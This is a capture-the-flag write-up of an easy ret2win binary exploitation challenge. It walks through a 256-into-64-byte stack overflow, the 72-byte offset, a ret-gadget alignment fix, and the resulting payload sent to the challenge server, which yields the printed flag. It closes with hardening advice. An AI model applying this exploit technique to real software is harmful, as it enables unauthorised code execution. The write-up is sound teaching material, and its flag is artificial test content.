# 01. Jeepney Dispatch (Pwn)

**Event:** Raijin CTF 2026 | **Category:** Pwn (Binary Exploitation) | **Difficulty:** Easy | **Points:** 100 | **Date solved:** 2026-12-02

> **Workflow & AI Assistance:** I inspected the binary mitigations, disassembled the vulnerable function, diagnosed the live crash, and executed the exploit against the target server, while using AI as a pair-hacking assistant for **automation, script writing, and deep binary analysis** (confirming stack frame layout, diagnosing the glibc `movaps` 16-byte stack-alignment crash, and writing the zero-dependency socket exploit `solve.py`).

---

### Plain-English Summary

Think of a program's memory like a stack of sticky notes. When a function runs, it sets aside a small 64-character box for your message — and right underneath that box sits a crucial note telling the computer **which instruction to return to when it finishes**.

- **The Puzzle:** We were given `dispatch` (a Linux terminal program for "Metro Manila Route 7") and a live server running it.
- **The Discovery:** The program reserved **64 bytes** of space for a memo, but mistakenly allowed the user to type up to **256 bytes** — with none of the modern safety guardrails enabled. Better yet, the program already contained a built-in hidden function (`dispatch_override`) whose sole job was to print the flag file (`/bin/cat /flag.txt`).
- **How I Solved It:** I sent 72 filler characters (`A`s) to completely overflow the 64-byte box and the 8-byte bookmark beside it, then wrote the exact memory address of `dispatch_override` into the return-address slot. After hitting a classic 64-bit Linux alignment crash inside `system()`, adding one tiny alignment step (`ret` gadget) right before the target address made the server print the flag cleanly.

---

### Challenge Description

```text
Jeepney Dispatch

Metro Manila Route 7 is using a new dispatch terminal. The program is
available for inspection. Connect to the remote service using the connection
details provided on the challenge page. Retrieve the flag.

Flag format: RAIJIN{...}
nc 201.18.214.233 10061
```

Given file: `dispatch` (64-bit Linux ELF executable). This is a classic **ret2win** ("return to the winning function") binary exploitation challenge.

---

### Reconnaissance

Before opening a disassembler, I checked the executable's format, security protections, and function list using `file` and `readelf`:

```bash
file dispatch
readelf -h dispatch        # PIE (randomized addresses)?
readelf -l dispatch        # GNU_STACK / NX (non-executable stack)?
readelf -s dispatch        # symbols: stack canary? system()? win function?
```

```text
dispatch: ELF 64-bit LSB executable, x86-64, dynamically linked,
          not stripped, with debug_info
```

Every single binary protection pointed straight to the same attack plan:

| Protection | State | Plain-English meaning |
|---|---|---|
| **PIE** (Address Randomization) | **Disabled** (`Type: EXEC`) | Function memory addresses never move — we can hardcode them directly. |
| **Stack canary** (Overflow guard) | **None** (`-fno-stack-protector`) | Nothing checks whether extra input spilled past the buffer. |
| **NX** (Non-Executable Stack) | **Enabled** (`GNU_STACK … RW`) | We can't run custom shellcode on the stack, so we jump to existing code instead. |
| **RELRO** | Partial | Irrelevant for this exploit path. |

Checking the symbol table showed `system` was already imported, alongside a telltale function named **`dispatch_override`** referencing the string `"/bin/cat /flag.txt"`. No address randomization + no overflow guard + a ready-made flag-printing function = classic **ret2win**.

---

### Solution

**1. Locate the buffer overflow.** Disassembling `receive_memo()` revealed the bug immediately:

```asm
sub    rsp, 0x40                 ; reserve 64-byte buffer at [rbp-0x40]
lea    rax, [rbp-0x40]
mov    edx, 0x100                ; read up to 256 bytes!
mov    rsi, rax
mov    edi, 0                    ; fd = stdin
call   read@plt                  ; read(0, buf, 0x100)
leave
ret
```

`read()` accepts **256 bytes into a 64-byte stack buffer** — easily overflowing past the buffer and right over the function's saved return address.

**2. Locate the target function.** Disassembling `dispatch_override()` at fixed address `0x401186`:

```asm
lea    rax, [rip+0xe78]          ; "/bin/cat /flag.txt"
mov    rdi, rax
call   system@plt
```

Redirecting execution to `0x401186` makes the server run `system("/bin/cat /flag.txt")` for us.

**3. Calculate the exact byte offset.** On 64-bit x86-64 Linux, the stack frame is laid out cleanly in order:
- **64 bytes** (`0x40`): the input buffer (`rbp-0x40` up to `rbp`)
- **+ 8 bytes**: the saved base pointer (`saved RBP`) sitting right behind the buffer
- **= 72 bytes** total padding before reaching the saved return address (`saved RIP`).

**4. First attempt (alignment crash) and the fix.** Overwriting the return address straight with `0x401186` actually *reached* `dispatch_override()` (the server printed `[DISPATCH] Override accepted.`), but then immediately crashed (`SIGSEGV`) *inside* `system()`.

Why? On 64-bit Linux (glibc), `system()` uses a fast SIMD instruction (`movaps`) that **requires the stack pointer (`RSP`) to be divisible by 16**. Jumping via `ret` instead of a normal `call` left `RSP` off by 8 bytes. Dropping a single bare `ret` instruction ("gadget" at `0x401016`) right before `0x401186` pops 8 bytes, realigns the stack cleanly to 16 bytes, and then jumps straight into `dispatch_override()`:

```python
payload = b"A"*72 + p64(0x401016) + p64(0x401186)
#         padding   ret gadget      dispatch_override
```

**5. Send the payload to the remote server.**

```bash
python3 solve.py 201.18.214.233 10061
```

```text
[DISPATCH] Override accepted.
RAIJIN{b199d55d-0dc7-48de-ad31-24a7bc52dade}
```

---

### Pivots & Dead Ends

- **Tried:** Returning directly to the win function with `b"A"*72 + p64(0x401186)` → **Result:** `dispatch_override()` started running and printed its banner, then crashed with `SIGSEGV` inside `system()` → **Why it failed:** glibc's `system()` runs a 16-byte-aligned `movaps` instruction; jumping straight in via `ret` left `RSP` misaligned by 8 bytes → **Pivot to:** Prepending one bare `ret` gadget (`0x401016`, found via `objdump -d dispatch | grep ret`) so the stack shifts by 8 bytes before entering `dispatch_override()`. *(Alternative fix: jump to `0x40118a` to skip the function's own `push rbp`.)*

---

### Solver Script

See [`solve.py`](solve.py). Uses only the Python standard library (`socket`, `struct`) — builds the `72-byte padding + ret gadget + dispatch_override` payload, delivers it over TCP, and extracts the flag from the server reply.

---

### Flag

`RAIJIN{b199d55d-0dc7-48de-ad31-24a7bc52dade}`

---

### Tools Used

- `file` / `readelf` / `objdump` — identifying the binary, inspecting security mitigations, calculating the buffer offset, and finding the `ret` gadget
- `python3` (`socket`, `struct`) — packing 64-bit little-endian addresses and sending the exploit over TCP

---

### Key Takeaways

- **Check mitigations first:** No PIE + no stack canary + an imported `system()` and a win function immediately tells you the entire plan (ret2win) before reading a single line of assembly.
- **Offset = buffer size + 8 (on x86-64):** Always account for the 8-byte saved base pointer (`RBP`) sitting between a local buffer and the saved return address.
- **The `movaps` crash is predictable:** If your exploit successfully enters a libc function like `system()` and immediately crashes there, check 16-byte stack alignment — one `ret` gadget fixes it every time.
- **AppSec / Hardening Angle:** Buffer overflows happen when input length (`256`) exceeds the allocated destination buffer (`64`). In production software, always match read bounds strictly to buffer sizes (`sizeof(buf)`), use memory-safe languages where practical, and compile C/C++ binaries with full hardening (`-fstack-protector-strong`, `-fPIE -pie`, Full RELRO, and Fortify Source).

---

### Plain-English Glossary

| Term | What it means |
|---|---|
| **Buffer overflow** | Pouring more data into a fixed-size memory slot than it can hold, spilling over into neighboring control data. |
| **Return address** | A memory bookmark saved on the stack telling a function where to jump back to once it finishes. |
| **ret2win** | A beginner-to-intermediate exploit technique that overwrites the return address so the program jumps into a hidden "winning" function already inside the binary. |
| **Stack canary** | A secret random guard value placed right before the return address; if an overflow tampers with it, the program aborts immediately. |
| **PIE (Position-Independent Executable)** | A defense that scrambles a program's memory addresses on every run so attackers can't hardcode where functions live. |
| **`ret` gadget** | A single existing `return` instruction borrowed from the binary to nudge the stack pointer by 8 bytes into 16-byte alignment. |
